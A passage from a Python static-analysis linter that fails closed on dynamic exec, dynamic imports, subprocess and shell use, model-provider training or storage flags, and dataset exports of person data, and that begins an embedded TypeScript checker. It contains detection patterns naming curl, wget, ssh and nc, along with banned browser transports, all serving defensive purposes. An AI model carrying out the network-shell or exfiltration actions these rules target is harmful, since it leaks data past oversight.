                                f"{relpath}:{node.lineno}: rebinding `{rhs_leaf}` outside allowlisted modules")
            if isinstance(node, ast.Assign):
                for tgt in node.targets:
                    if isinstance(tgt, ast.Subscript):
                        for k_str in _resolve_strings(tgt.slice, env):
                            _check_kv_pair(k_str, node.value, env, relpath, node.lineno, findings)
                    elif isinstance(tgt, ast.Attribute):
                        a_low = tgt.attr.lower()
                        if a_low == "store" and _is_truthy_store_value(node.value, env):
                            findings.append(
                                f"{relpath}:{node.lineno}: opt-in provider storage attribute assignment `.store = {ast.unparse(node.value)}`")
                        elif a_low in BANNED_TRAINING_KEYS:
                            findings.append(
                                f"{relpath}:{node.lineno}: banned training/retention attribute assignment `.{tgt.attr}`")

        # 2d. Calls
        if isinstance(node, ast.Call):
            callee = _dotted_name(node.func) or ""
            callee_leaf = callee.split(".")[-1] if callee else ""

            if enforce_model_call_seams:
                if callee_leaf == "stream_call" and relpath not in ALLOWED_STREAM_CALL_MODULES:
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted call to `stream_call` (`{callee}`)")
                if callee_leaf in ("make_anthropic_call", "make_openai_compat_call") and relpath not in ALLOWED_PROVIDER_FACTORY_MODULES:
                    findings.append(
                        f"{relpath}:{node.lineno}: unallowlisted call to provider factory `{callee}`")

            # Banned dynamic execution (`exec`, `eval`, `compile`).
            if callee_leaf in BANNED_DYNAMIC_EXEC_CALLS and (
                callee == callee_leaf or any(callee == f"{a}.{callee_leaf}" for a in builtins_aliases)
            ):
                findings.append(
                    f"{relpath}:{node.lineno}: banned dynamic execution call `{callee}(...)` fails closed")

            # Dynamic imports
            is_dyn_import = (
                callee in builtin_import_aliases
                or callee in import_module_aliases
                or callee in spec_from_file_aliases
                or any(callee == f"{a}.import_module" or callee == f"{a}.reload"
                       or callee == f"{a}.__import__"
                       or callee == f"{a}.util.find_spec"
                       or callee == f"{a}.util.spec_from_file_location"
                       for a in importlib_aliases)
                or any(callee == f"{a}.find_spec" or callee == f"{a}.spec_from_file_location"
                       for a in importlib_util_aliases)
                or any(callee == f"{a}.__import__" for a in builtins_aliases)
            )
            if is_dyn_import and id(node) not in allowed_spec_attr_ids:
                target_node: ast.AST | None = node.args[0] if node.args else None
                if target_node is None:
                    for kw in node.keywords:
                        if kw.arg in ("name", "fullname", "module"):
                            target_node = kw.value
                            break
                mod_args = _resolve_strings(target_node, env) if target_node is not None else set()
                if not mod_args:
                    if fail_on_unresolvable_dynamic_import:
                        findings.append(
                            f"{relpath}:{node.lineno}: unresolvable dynamic import `{callee}(...)` fails closed")
                else:
                    for mod_arg in sorted(mod_args):
                        banned = _is_banned_library(mod_arg)
                        if banned is not None:
                            findings.append(
                                f"{relpath}:{node.lineno}: dynamic import of banned library `{mod_arg}` via `{callee}`")
                        net = _network_module_of(mod_arg)
                        if net is not None and allowed_outbound is not None:
                            permitted = allowed_outbound.get(relpath, frozenset())
                            if net not in permitted:
                                findings.append(
                                    f"{relpath}:{node.lineno}: dynamic import of unallowlisted network module `{mod_arg}`")
                        if callee_leaf == "spec_from_file_location":
                            findings.append(
                                f"{relpath}:{node.lineno}: unallowlisted `spec_from_file_location` for `{mod_arg}`")

            # Reflection: `getattr` / `builtins.getattr` / `object.__getattribute__` / `type.__getattribute__`
            is_getattr = (
                callee in getattr_aliases
                or any(callee == f"{a}.getattr" for a in builtins_aliases)
                or callee in ("object.__getattribute__", "type.__getattribute__")
            )
            if is_getattr and len(node.args) >= 2:
                attr_vals = _resolve_strings(node.args[1], env)
                if not attr_vals:
                    obj_name = (_dotted_name(node.args[0]) or "").split(".")[-1]
                    if obj_name in builtins_aliases | importlib_aliases | {"client", "provider", "oidc", "tsa", "sys"}:
                        findings.append(
                            f"{relpath}:{node.lineno}: unresolvable dynamic `getattr({obj_name}, ...)` fails closed")
                for attr_val in sorted(attr_vals):
                    _check_sensitive_symbol(
                        attr_val, relpath, node.lineno, "dynamic getattr",
                        enforce_model_call_seams=enforce_model_call_seams, findings=findings,
                    )

            # `setattr(obj, 'store', True)` / `object.__setattr__(obj, 'store', True)`
            is_setattr = (
                callee in setattr_aliases
                or any(callee == f"{a}.setattr" for a in builtins_aliases)
                or callee == "object.__setattr__"
            )
            if is_setattr and len(node.args) >= 3:
                for attr_val in sorted(_resolve_strings(node.args[1], env)):
                    _check_kv_pair(attr_val, node.args[2], env, relpath, node.lineno, findings)

            # `operator.attrgetter` / `operator.methodcaller`
            is_op_getter = (
                callee in operator_getter_aliases
                or any(callee in (f"{a}.attrgetter", f"{a}.methodcaller") for a in operator_aliases)
            )
            if is_op_getter and node.args:
                resolved_any = False
                for arg in node.args[:1] if callee_leaf == "methodcaller" else node.args:
                    vals = _resolve_strings(arg, env)
                    if vals:
                        resolved_any = True
                    for v in sorted(vals):
                        for seg in v.split("."):
                            _check_sensitive_symbol(
                                seg, relpath, node.lineno, f"`{callee}`",
                                enforce_model_call_seams=enforce_model_call_seams, findings=findings,
                            )
                if not resolved_any:
                    findings.append(
                        f"{relpath}:{node.lineno}: unresolvable `{callee}(...)` fails closed")

            # `functools.partial(fn, ...)` wrapping a dynamic-import/exec/seam function
            is_partial = (
                callee in partial_aliases
                or any(callee == f"{a}.partial" for a in functools_aliases)
            )
            if is_partial and node.args:
                fn_chain = _dotted_name(node.args[0]) or ""
                fn_leaf = fn_chain.split(".")[-1] if fn_chain else ""
                if fn_leaf:
                    _check_sensitive_symbol(
                        fn_leaf, relpath, node.lineno, "`functools.partial`",
                        enforce_model_call_seams=enforce_model_call_seams, findings=findings,
                    )

            # `vars(obj).get(...)` / `sys.modules.get(...)` / `obj.__dict__.get(...)`
            if isinstance(node.func, ast.Attribute) and node.func.attr == "get" and node.args:
                recv = node.func.value
                recv_name = _dotted_name(recv) or ""
                is_sys_mods = any(recv_name == f"{a}.modules" for a in sys_aliases)
                is_vars_or_dict = (
                    (isinstance(recv, ast.Call) and _dotted_name(recv.func) == "vars")
                    or (isinstance(recv, ast.Attribute) and recv.attr == "__dict__")
                )
                if is_sys_mods:
                    keys = _resolve_strings(node.args[0], env)
                    if not keys:
                        findings.append(
                            f"{relpath}:{node.lineno}: unresolvable `sys.modules.get(...)` fails closed")
                    for k in sorted(keys):
                        if _is_banned_library(k):
                            findings.append(
                                f"{relpath}:{node.lineno}: `sys.modules.get` lookup of banned library `{k}`")
                        net = _network_module_of(k)
                        if net is not None and allowed_outbound is not None:
                            if net not in allowed_outbound.get(relpath, frozenset()):
                                findings.append(
                                    f"{relpath}:{node.lineno}: `sys.modules.get` lookup of unallowlisted network `{k}`")
                if is_vars_or_dict:
                    for k in sorted(_resolve_strings(node.args[0], env)):
                        _check_sensitive_symbol(
                            k, relpath, node.lineno, "`vars()/.__dict__.get`",
                            enforce_model_call_seams=enforce_model_call_seams, findings=findings,
                        )
                else:
                    # Catch `fn.__globals__["__builtins__"].get("__import__")` and similar dict lookups
                    for k in sorted(_resolve_strings(node.args[0], env)):
                        if k in DYNAMIC_IMPORT_ATTRS or k in BANNED_DYNAMIC_EXEC_CALLS:
                            findings.append(
                                f"{relpath}:{node.lineno}: `.get({k!r})` lookup of dynamic-import/exec symbol")

            # `json.loads(...)` static payload audit (P1-1)
            if callee in ("json.loads", "loads") and node.args:
                for raw_json in sorted(_resolve_strings(node.args[0], env)):
                    try:
                        parsed = json.loads(raw_json)
                    except (ValueError, TypeError):
                        continue
                    _check_json_payload_object(parsed, relpath, node.lineno, findings)

            # `dict.fromkeys(['store'], True)` (P1-1)
            if isinstance(node.func, ast.Attribute) and node.func.attr == "fromkeys" and node.args:
                val_arg = node.args[1] if len(node.args) >= 2 else ast.Constant(value=None)
                if isinstance(node.args[0], (ast.List, ast.Tuple, ast.Set)):
                    for k_elt in node.args[0].elts:
                        for k_str in _resolve_strings(k_elt, env):
                            _check_kv_pair(k_str, val_arg, env, relpath, node.lineno, findings)

            # Direct call to banned function name or dataset writer method
            if callee:
                leaf_low = callee_leaf.lower()
                leaf_tokens = set(_split_identifier_tokens(callee_leaf))
                if leaf_low in BANNED_FULL_IDENTIFIERS or (leaf_tokens & BANNED_IDENTIFIER_TOKENS):
                    findings.append(
                        f"{relpath}:{node.lineno}: call to banned training/dataset function `{callee}`")
                if check_dataset_exports and leaf_low in (
                    "write_parquet", "to_parquet", "write_table",
                    "write_feather", "to_feather", "write_ipc",
                    "save_to_disk", "push_to_hub", "to_csv", "tfrecordwriter",
                ):
                    tbl_note = (f" alongside person-data tables {sorted(person_tables_referenced)}"
                                if person_tables_referenced else "")
                    findings.append(
                        f"{relpath}:{node.lineno}: dataset export call `{callee}`{tbl_note}")
                if check_dataset_exports and leaf_low == "to_json":
                    for kw in node.keywords:
                        if kw.arg == "lines" and _is_truthy_store_value(kw.value, env):
                            findings.append(
                                f"{relpath}:{node.lineno}: JSONL export call `{callee}(..., lines=True)`")

            # `dict(zip(["model", "store"], ["m", True]))`
            if callee == "dict" and len(node.args) == 1 and isinstance(node.args[0], ast.Call):
                inner = node.args[0]
                if _dotted_name(inner.func) == "zip" and len(inner.args) >= 2:
                    keys_arg, vals_arg = inner.args[0], inner.args[1]
                    if isinstance(keys_arg, (ast.List, ast.Tuple)) and isinstance(vals_arg, (ast.List, ast.Tuple)):
                        for k_node, v_node in zip(keys_arg.elts, vals_arg.elts):
                            for k_str in _resolve_strings(k_node, env):
                                _check_kv_pair(k_str, v_node, env, relpath, node.lineno, findings)

            # Keyword arguments (`store=True`, `purpose="fine-tune"`, `allow_training=True`)
            for kw in node.keywords:
                if not kw.arg:
                    continue
                k_low = kw.arg.lower()
                if k_low == "store" and _is_truthy_store_value(kw.value, env):
                    findings.append(
                        f"{relpath}:{node.lineno}: opt-in provider storage kwarg `store={ast.unparse(kw.value)}`")
                elif k_low in BANNED_TRAINING_KEYS:
                    findings.append(
                        f"{relpath}:{node.lineno}: banned training/retention kwarg `{kw.arg}`")
                elif k_low == "purpose":
                    for p_val in _resolve_strings(kw.value, env):
                        if p_val.strip().lower() in BANNED_PURPOSE_VALUES:
                            findings.append(
                                f"{relpath}:{node.lineno}: training upload kwarg `purpose={p_val!r}`")

            # Shell HTTP, `os.system`/`os.popen`/`os.exec*`/`os.spawn*`, `shell=True`,
            # `getoutput`, `-c*`, `-m`, and closed-allowlist `openssl`-only subprocesses in `packages/`
            is_os_exec = (
                callee in os_exec_aliases
                or any(callee == f"{a}.{fn}" for a in os_aliases for fn in OS_EXEC_FUNCS)
            )
            if is_os_exec:
                findings.append(
                    f"{relpath}:{node.lineno}: forbidden process execution call `{callee}(...)`")
            is_subproc = (
                callee in subprocess_aliases
                or any(callee.startswith(f"{a}.") for a in subprocess_aliases)
            )
            if is_subproc and allowed_outbound is not None:
                if callee_leaf in ("getoutput", "getstatusoutput"):
                    findings.append(
                        f"{relpath}:{node.lineno}: forbidden shell subprocess call `{callee}(...)`")
                for kw in node.keywords:
                    if kw.arg == "shell" and _is_truthy_store_value(kw.value, env):
                        findings.append(
                            f"{relpath}:{node.lineno}: `shell=True` in `{callee}(...)` fails closed")
                    if kw.arg == "executable":
                        findings.append(
                            f"{relpath}:{node.lineno}: `executable=` override in `{callee}(...)` fails closed")
                is_subproc_exec = callee_leaf in ("run", "Popen", "call", "check_call", "check_output")
                cmd_nodes: list[ast.AST] = list(node.args)
                for kw in node.keywords:
                    if kw.arg == "args":
                        cmd_nodes.append(kw.value)
                if is_subproc_exec:
                    if any(kw.arg is None for kw in node.keywords):
                        findings.append(
                            f"{relpath}:{node.lineno}: `**kwargs` in `{callee}(...)` fails closed")
                    if any(isinstance(a, ast.Starred) for a in node.args):
                        findings.append(
                            f"{relpath}:{node.lineno}: `*args` in `{callee}(...)` fails closed")
                    if not cmd_nodes:
                        findings.append(
                            f"{relpath}:{node.lineno}: empty/indirect command in `{callee}(...)` fails closed")
                for cnode in cmd_nodes:
                    is_openssl_ts_cms = False
                    if (
                        isinstance(cnode, (ast.List, ast.Tuple))
                        and len(cnode.elts) >= 2
                        and not isinstance(cnode.elts[0], ast.Starred)
                        and not isinstance(cnode.elts[1], ast.Starred)
                    ):
                        head_name = _dotted_name(cnode.elts[0]) or ""
                        head_strs = _resolve_strings(cnode.elts[0], env)
                        is_openssl_bin = (
                            (relpath == "packages/spine/proof/tsa.py" and head_name == "OPENSSL")
                            or (bool(head_strs) and all(pathlib.PurePosixPath(s).name == "openssl" for s in head_strs))
                        )
                        subcmd_strs = _resolve_strings(cnode.elts[1], env)
                        is_openssl_ts_cms = is_openssl_bin and bool(subcmd_strs) and subcmd_strs <= {"ts", "cms"}
                    toks = _shell_tokens_from_expr(cnode, env)
                    for tok in toks:
                        base_bin = pathlib.PurePosixPath(tok).name.lower()
                        if base_bin in SHELL_HTTP_BINARIES:
                            findings.append(
                                f"{relpath}:{node.lineno}: shell outbound HTTP invocation `{tok}` via `{callee}`")
                        if not is_openssl_ts_cms and tok.startswith("-c") and len(tok) >= 2:
                            findings.append(
                                f"{relpath}:{node.lineno}: inline `-c` subprocess flag `{tok[:40]}` fails closed")
                        if forbid_test_imports and tok.startswith("-m") and (len(tok) == 2 or tok.startswith("-m")):
                            if tok == "-m" or tok.startswith("-mhttp") or tok.startswith("-murllib"):
                                findings.append(
                                    f"{relpath}:{node.lineno}: `-m` subprocess module flag `{tok[:40]}` fails closed")
                    # Closed positive allowlist in shipped `packages/`: only `openssl (ts|cms)` list invocations!
                    if forbid_test_imports and is_subproc_exec:
                        if not is_openssl_ts_cms:
                            findings.append(
                                f"{relpath}:{node.lineno}: unallowlisted subprocess command in `packages/` "
                                f"(only `openssl ts|cms` list invocations are permitted)")
                    # Closed per-file subprocess allowlist in `evals/`
                    if not forbid_test_imports and is_subproc_exec:
                        eval_subproc_ok = False
                        if relpath == "evals/tranche/canary62.py":
                            eval_subproc_ok = (
                                isinstance(cnode, (ast.List, ast.Tuple))
                                and len(cnode.elts) == 2
                                and not any(isinstance(e, ast.Starred) for e in cnode.elts)
                                and _resolve_strings(cnode.elts[0], env) == {"bash"}
                                and ast.unparse(cnode.elts[1]) == "str(REPO / 'evals/tranche/run62.sh')"
                            )
                        elif relpath == "evals/statespec_shards.py":
                            if isinstance(cnode, (ast.List, ast.Tuple)) and len(cnode.elts) >= 2:
                                is_unittest = (
                                    len(cnode.elts) >= 3
                                    and not any(isinstance(e, ast.Starred) for e in cnode.elts[:3])
                                    and _dotted_name(cnode.elts[0]) == "sys.executable"
                                    and _resolve_strings(cnode.elts[1], env) == {"-m"}
                                    and _resolve_strings(cnode.elts[2], env) == {"unittest"}
                                )
                                is_docker_rm = (
                                    not any(isinstance(e, ast.Starred) for e in cnode.elts[:2])
                                    and _resolve_strings(cnode.elts[0], env) == {"docker"}
                                    and _resolve_strings(cnode.elts[1], env) == {"rm"}
                                )
                                eval_subproc_ok = is_unittest or is_docker_rm
                        elif relpath == "evals/run_evals.py":
                            fn_here = enclosing_fns.get(id(node))
                            eval_subproc_ok = (
                                fn_here is not None
                                and fn_here.name == "run_command_list"
                                and isinstance(cnode, ast.Call)
                                and _dotted_name(cnode.func) == "shlex.split"
                                and len(cnode.args) == 1
                                and isinstance(cnode.args[0], ast.Name)
                                and cnode.args[0].id == "cmd"
                            )
                        if not eval_subproc_ok:
                            findings.append(
                                f"{relpath}:{node.lineno}: unallowlisted subprocess command in `evals/` fails closed")

            if relpath == "evals/run_evals.py" and callee_leaf == "run_command_list":
                for sub in ast.walk(node):
                    if isinstance(sub, ast.Constant) and isinstance(sub.value, str):
                        if re.search(r"\b(?:curl|wget|pip\d*|npm|npx|ssh|scp|nc|ncat)\b|https?://", sub.value, re.IGNORECASE):
                            findings.append(
                                f"{relpath}:{sub.lineno}: forbidden network/install command `{sub.value[:120]}` in `run_command_list`")

            # `dict.setdefault("store", True)` / `dict.setdefault("X-OpenAI-Data-Sharing", ...)`
            if isinstance(node.func, ast.Attribute) and node.func.attr == "setdefault" and len(node.args) >= 1:
                v_node = node.args[1] if len(node.args) >= 2 else None
                for k_str in _resolve_strings(node.args[0], env):
                    _check_kv_pair(k_str, v_node, env, relpath, node.lineno, findings)

            # Invariant D: file-write & archive/db sinks in modules referencing PERSON_DATA_TABLES
            # OR inside any function that also executes dynamic/non-static SQL!
            if check_dataset_exports:
                is_builtin_open = (
                    (isinstance(node.func, ast.Name) and node.func.id in ({"open"} | io_open_aliases))
                    or (isinstance(node.func, ast.Attribute)
                        and isinstance(node.func.value, ast.Name)
                        and node.func.value.id in (io_aliases | gzip_aliases)
                        and node.func.attr == "open")
                )
                is_os_write = (
                    (isinstance(node.func, ast.Name) and node.func.id in os_write_aliases)
                    or (isinstance(node.func, ast.Attribute)
                        and isinstance(node.func.value, ast.Name)
                        and node.func.value.id in os_aliases
                        and node.func.attr in ("open", "fdopen", "write"))
                )
                is_shutil_write = (
                    (isinstance(node.func, ast.Name) and node.func.id in shutil_write_aliases)
                    or (isinstance(node.func, ast.Attribute)
                        and isinstance(node.func.value, ast.Name)
                        and node.func.value.id in shutil_aliases
                        and node.func.attr in ("copy", "copy2", "copyfile", "copyfileobj", "move"))
                )
                is_path_open = (
                    isinstance(node.func, ast.Attribute)
                    and node.func.attr == "open"
                    and not is_builtin_open
                    and not is_os_write
                    and callee != "_OPENER.open"
                )
                is_fileio = callee in fileio_aliases or any(callee == f"{m}.FileIO" for m in io_aliases)
                is_zip_or_tar = (
                    callee in zipfile_cls_aliases
                    or any(callee == f"{m}.ZipFile" for m in zipfile_aliases)
                    or any(callee == f"{m}.open" for m in tarfile_aliases)
                )
                is_named_tmp = (
                    callee in named_tmp_aliases
                    or any(callee in (f"{m}.NamedTemporaryFile", f"{m}.SpooledTemporaryFile", f"{m}.mkstemp")
                           for m in tempfile_aliases)
                )
                is_sqlite = any(callee == f"{m}.connect" for m in sqlite3_aliases)
                is_path_write = isinstance(node.func, ast.Attribute) and node.func.attr in ("write_text", "write_bytes")
                is_log_file_handler = callee_leaf in (
                    "FileHandler", "RotatingFileHandler", "TimedRotatingFileHandler", "WatchedFileHandler"
                )
                is_log_config = (
                    (callee_leaf == "basicConfig"
                     and any(kw.arg in ("filename", "handlers") or kw.arg is None for kw in node.keywords))
                    or callee.startswith("logging.config.")
                    or callee_leaf in ("dictConfig", "fileConfig")
                )

                write_triggered = (
                    (is_builtin_open and _is_write_open_mode(node, env, mode_pos_index=1))
                    or (is_path_open and _is_write_open_mode(node, env, mode_pos_index=0))
                    or (is_fileio and _is_write_open_mode(node, env, mode_pos_index=1))
                    or (is_zip_or_tar and _is_write_open_mode(node, env, mode_pos_index=1))
                    or is_os_write
                    or is_shutil_write
                    or is_named_tmp
                    or is_sqlite
                    or is_path_write
                    or is_log_file_handler
                    or is_log_config
                )
                if write_triggered:
                    fn_node = enclosing_fns.get(id(node))
                    fn_has_dynamic_sql = fn_node is not None and any(
                        isinstance(c, ast.Call)
                        and isinstance(c.func, ast.Attribute)
                        and c.func.attr == "execute"
                        and (not c.args or not _resolve_strings(c.args[0], env))
                        for c in ast.walk(fn_node)
                    )
                    if (person_tables_referenced or fn_has_dynamic_sql) and not (
                        is_builtin_open and _is_audited_worker_ca_pin_write(relpath, node, fn_node, env)
                    ):
                        reason = (
                            f"person-data tables {sorted(person_tables_referenced)}"
                            if person_tables_referenced else "non-static SQL in the same function"
                        )
                        findings.append(
                            f"{relpath}:{node.lineno}: file/archive/db write `{callee}(...)` in module with {reason}")

        # 2d-bis. Subscript lookup of dynamic-import/exec/model-call symbols & `sys.modules[...]`
        if isinstance(node, ast.Subscript):
            recv_name = _dotted_name(node.value) or ""
            is_sys_mods = any(recv_name == f"{a}.modules" for a in sys_aliases)
            slice_vals = _resolve_strings(node.slice, env)
            if is_sys_mods:
                if not slice_vals:
                    findings.append(
                        f"{relpath}:{node.lineno}: unresolvable `sys.modules[...]` lookup fails closed")
                for k_str in sorted(slice_vals):
                    if _is_banned_library(k_str):
                        findings.append(
                            f"{relpath}:{node.lineno}: `sys.modules[...]` lookup of banned library `{k_str}`")
                    net = _network_module_of(k_str)
                    if net is not None and allowed_outbound is not None:
                        if net not in allowed_outbound.get(relpath, frozenset()):
                            findings.append(
                                f"{relpath}:{node.lineno}: `sys.modules[...]` lookup of unallowlisted network `{k_str}`")
            for k_str in sorted(slice_vals):
                _check_sensitive_symbol(
                    k_str, relpath, node.lineno, "subscript lookup",
                    enforce_model_call_seams=enforce_model_call_seams, findings=findings,
                )

        # 2e. Dict literals & Dict comprehensions (`{k: True for k in ['store']}`)
        if isinstance(node, ast.Dict):
            for k_node, v_node in zip(node.keys, node.values):
                for k_str in _resolve_strings(k_node, env):
                    _check_kv_pair(k_str, v_node, env, relpath, node.lineno, findings)

        if isinstance(node, ast.DictComp):
            comp_env = dict(env)
            for gen in node.generators:
                if isinstance(gen.target, ast.Name) and isinstance(gen.iter, (ast.List, ast.Tuple, ast.Set)):
                    vals: set[str] = set()
                    for elt in gen.iter.elts:
                        vals.update(_resolve_strings(elt, env))
                    if vals:
                        comp_env[gen.target.id] = vals
            for k_str in _resolve_strings(node.key, comp_env):
                _check_kv_pair(k_str, node.value, comp_env, relpath, node.lineno, findings)

        # 2f. 2-element Tuple or List KV pairs
        if isinstance(node, (ast.Tuple, ast.List)) and len(node.elts) == 2:
            for k_str in _resolve_strings(node.elts[0], env):
                _check_kv_pair(k_str, node.elts[1], env, relpath, node.lineno, findings)

        # 2g. String / concat / f-string / format / replace / urljoin / slice / hex / Name expressions
        if isinstance(node, (ast.Constant, ast.BinOp, ast.JoinedStr, ast.Call, ast.Subscript, ast.Name)):
            if isinstance(node, ast.Constant) and id(node) in doc_ids:
                continue
            if isinstance(node, ast.Name) and node.id not in env:
                continue
            if isinstance(node, ast.Call):
                callee_str = _dotted_name(node.func) or ""
                if not (
                    (isinstance(node.func, ast.Attribute) and node.func.attr in ("join", "format", "replace", "decode"))
                    or callee_str in ("urljoin", "bytes.fromhex")
                    or callee_str.endswith(".urljoin")
                ):
                    continue
            if isinstance(node, ast.BinOp) and not isinstance(node.op, (ast.Add, ast.Mod)):
                continue
            for resolved in sorted(_resolve_strings(node, env)):
                if not resolved:
                    continue
                for label, pat in BANNED_ENDPOINT_PATTERNS:
                    if pat.search(resolved):
                        findings.append(
                            f"{relpath}:{node.lineno}: {label} literal `{resolved[:120]}`")
                low_res = resolved.strip().lower()
                if low_res in BANNED_TRAINING_HEADERS:
                    findings.append(
                        f"{relpath}:{node.lineno}: banned training/retention header literal `{resolved}`")
                if check_dataset_exports:
                    if person_tables_referenced and _SQL_COPY_TO_RE.search(resolved):
                        findings.append(
                            f"{relpath}:{node.lineno}: SQL `COPY ... TO` dump in module referencing "
                            f"person-data tables {sorted(person_tables_referenced)}")
                    if resolved not in allowed_lits_here:
                        for ext in DATASET_EXTENSIONS:
                            if re.search(rf"{re.escape(ext)}{_COMPRESSION_SUFFIX_RE}(?:$|[\"'?\s/,;)])", low_res):
                                tbl_note = (f" alongside person-data tables {sorted(person_tables_referenced)}"
                                            if person_tables_referenced else "")
                                findings.append(
                                    f"{relpath}:{node.lineno}: dataset export file extension `{ext}` "
                                    f"in `{resolved[:120]}`{tbl_note}")

    return sorted(set(findings))


def _check_kv_pair(
    key: str,
    val_node: ast.AST | None,
    env: dict[str, set[str]],
    relpath: str,
    lineno: int,
    findings: list[str],
) -> None:
    k_low = key.strip().lower()
    if k_low == "store" and _is_truthy_store_value(val_node, env):
        val_txt = ast.unparse(val_node) if val_node is not None else "True"
        findings.append(
            f"{relpath}:{lineno}: opt-in provider storage key `\"store\": {val_txt}`")
    elif k_low in BANNED_TRAINING_KEYS:
        findings.append(
            f"{relpath}:{lineno}: banned training/retention payload key `{key}`")
    elif k_low in BANNED_TRAINING_HEADERS:
        findings.append(
            f"{relpath}:{lineno}: banned training/retention header `{key}`")
    elif k_low == "purpose":
        for p_val in _resolve_strings(val_node, env):
            if p_val.strip().lower() in BANNED_PURPOSE_VALUES:
                findings.append(
                    f"{relpath}:{lineno}: training upload payload `\"purpose\": {p_val!r}`")


# ── Frontend TypeScript Compiler AST Worker (`web/src/`) & HTML Parser ────────

_TS_WORKER_JS = r"""
const readline = require('readline');
const ts = require(process.argv[1]);

const BANNED_JS_PACKAGES = new Set(JSON.parse(process.argv[2]));
const BANNED_JS_HOSTS = JSON.parse(process.argv[3]);
const BANNED_TRAINING_KEYS = new Set(JSON.parse(process.argv[4]));
const BANNED_TRAINING_HEADERS = new Set(JSON.parse(process.argv[5]));
const BANNED_PURPOSE_VALUES = new Set(JSON.parse(process.argv[6]));
const ALLOWED_WEB_IMPORTS = new Set(JSON.parse(process.argv[7]));
const BANNED_TRANSPORTS = new Set([
  'sendBeacon', 'XMLHttpRequest', 'WebSocket', 'EventSource',
  'RTCPeerConnection', 'webkitRTCPeerConnection', 'mozRTCPeerConnection',
  'Worker', 'SharedWorker', 'serviceWorker', 'eval', 'Function',
  'BroadcastChannel', 'Proxy', 'postMessage',
  'innerHTML', 'outerHTML', 'insertAdjacentHTML', 'createElement', 'backgroundImage',
]);
const BANNED_ELEMENT_ACCESS_OBJECTS = new Set([
  'window', 'globalThis', 'self', 'navigator', 'document', 'JSON', 'Object', 'Reflect', 'location',
]);
const BANNED_BARE_GLOBALS = new Set([
  'window', 'globalThis', 'self', 'navigator', 'document', 'location', 'JSON', 'Object', 'Reflect',
]);
const BANNED_JSX_TAGS = new Set(['script', 'iframe', 'img']);

const BANNED_ENDPOINT_RES = [
  ['fine-tuning endpoint', /(?:^|\/|\b)v\d+\/fine[_-]tun(?:ing|es?)\b|(?:^|\/)fine[_-]tun(?:ing|es?)(?:\/|\b)|\bfine[_-]tun(?:ing|es?)\/(?:jobs|models)\b|(?:^|\/)finetun(?:e|ing)\b/i],
  ['provider file-upload endpoint', /(?:^|\/|\b)v\d+\/files(?:\/|$|\?|["'])|(?:^|\/)files\/upload\b|(?:^|\/|\b)v\d+\/uploads\b/i],
  ['provider batch endpoint', /(?:^|\/|\b)v\d+\/(?:messages\/)?batches\b/i],
  ['tuned-model endpoint', /(?:^|\/)tunedmodels\b|\btunedmodels\/|(?:^|\/)tuningjobs\b/i],
  ['provider training endpoint', /(?:^|\/|\b)v\d+\/training(?:_jobs|s)?\b|(?:^|\/)training[_-]jobs\b|(?:^|\/)train[_-]model\b/i],
  ['provider eval/feedback training endpoint', /(?:^|\/|\b)v\d+\/(?:evals|feedback)\b/i],
];

const EXTERNAL_URL_RE = /(?:https?|wss?):\/\/|\{\}:\/\//i;
const PROTO_REL_URL_RE = /^\/\/[a-z0-9._-]+(?:\/|:|$)/i;

function unwrap(node) {
  while (
    node && (
      ts.isParenthesizedExpression(node) ||
      ts.isAsExpression(node) ||
      ts.isTypeAssertionExpression(node) ||
      ts.isNonNullExpression(node) ||
      (ts.isSatisfiesExpression && ts.isSatisfiesExpression(node))
    )
  ) {
    node = node.expression;
  }
  return node;
}

function cap(set) {
  if (set.size <= 32) return set;
  return new Set(Array.from(set).sort().slice(0, 32));
}

function resolveStrings(node, env, arrayEnv) {
  node = unwrap(node);
  if (!node) return new Set();
  if (ts.isStringLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) {
    return new Set([node.text]);
  }
  if (ts.isIdentifier(node)) {
    return new Set(env.get(node.text) || []);
  }
  if (ts.isTemplateExpression(node)) {
    let acc = [node.head.text];
    for (const span of node.templateSpans) {
      const vals = Array.from(resolveStrings(span.expression, env, arrayEnv));
      const pieces = vals.length ? vals : ['{}'];
      const next = [];
      for (const a of acc) {
        for (const p of pieces) {
          next.push(a + p + span.literal.text);
          if (next.length >= 32) break;
        }
        if (next.length >= 32) break;
      }
      acc = next;
    }
    return new Set(acc);
  }
  if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.PlusToken) {
    const lefts = resolveStrings(node.left, env, arrayEnv);
    const rights = resolveStrings(node.right, env, arrayEnv);
    const out = new Set();
    if (lefts.size && rights.size) {
      for (const l of lefts) for (const r of rights) out.add(l + r);
    } else if (lefts.size) {
      for (const l of lefts) out.add(l + '{}');
    } else if (rights.size) {
      for (const r of rights) out.add('{}' + r);
    }
    return cap(out);
  }
  if (ts.isCallExpression(node) && ts.isPropertyAccessExpression(node.expression)) {
    const method = node.expression.name.text;
    if (method === 'concat') {
      let acc = Array.from(resolveStrings(node.expression.expression, env, arrayEnv));
      if (!acc.length) return new Set();
      for (const arg of node.arguments) {
        const vals = Array.from(resolveStrings(arg, env, arrayEnv));
        const pieces = vals.length ? vals : ['{}'];
        const next = [];
        for (const a of acc) for (const p of pieces) if (next.length < 32) next.push(a + p);
        acc = next;
      }
      return new Set(acc);
    }
    if (method === 'join') {
      const recv = unwrap(node.expression.expression);
      const sepVals = node.arguments.length ? Array.from(resolveStrings(node.arguments[0], env, arrayEnv)) : [','];
      if (!sepVals.length) return new Set();
      let elemSets = null;
      if (ts.isArrayLiteralExpression(recv)) {
        elemSets = recv.elements.map((e) => Array.from(resolveStrings(e, env, arrayEnv)));
      } else if (ts.isIdentifier(recv) && arrayEnv && arrayEnv.has(recv.text)) {
        elemSets = arrayEnv.get(recv.text);
      }
      if (elemSets && elemSets.length && elemSets.every((s) => s.length)) {
        let combos = [[]];
        for (const es of elemSets) {
          const next = [];
          for (const c of combos) for (const v of es) if (next.length < 32) next.push(c.concat([v]));
          combos = next;
        }
        const out = new Set();
        for (const s of sepVals) for (const c of combos) out.add(c.join(s));
        return cap(out);
      }
    }
    if (method === 'replace' && node.arguments.length >= 2) {
      const bases = resolveStrings(node.expression.expression, env, arrayEnv);
      const olds = resolveStrings(node.arguments[0], env, arrayEnv);
      const news = resolveStrings(node.arguments[1], env, arrayEnv);
      const out = new Set();
      for (const b of bases) for (const o of olds) for (const n of news) out.add(b.replace(o, n));
      return cap(out);
    }
    if (
      (method === 'fromCharCode' || method === 'fromCodePoint') &&
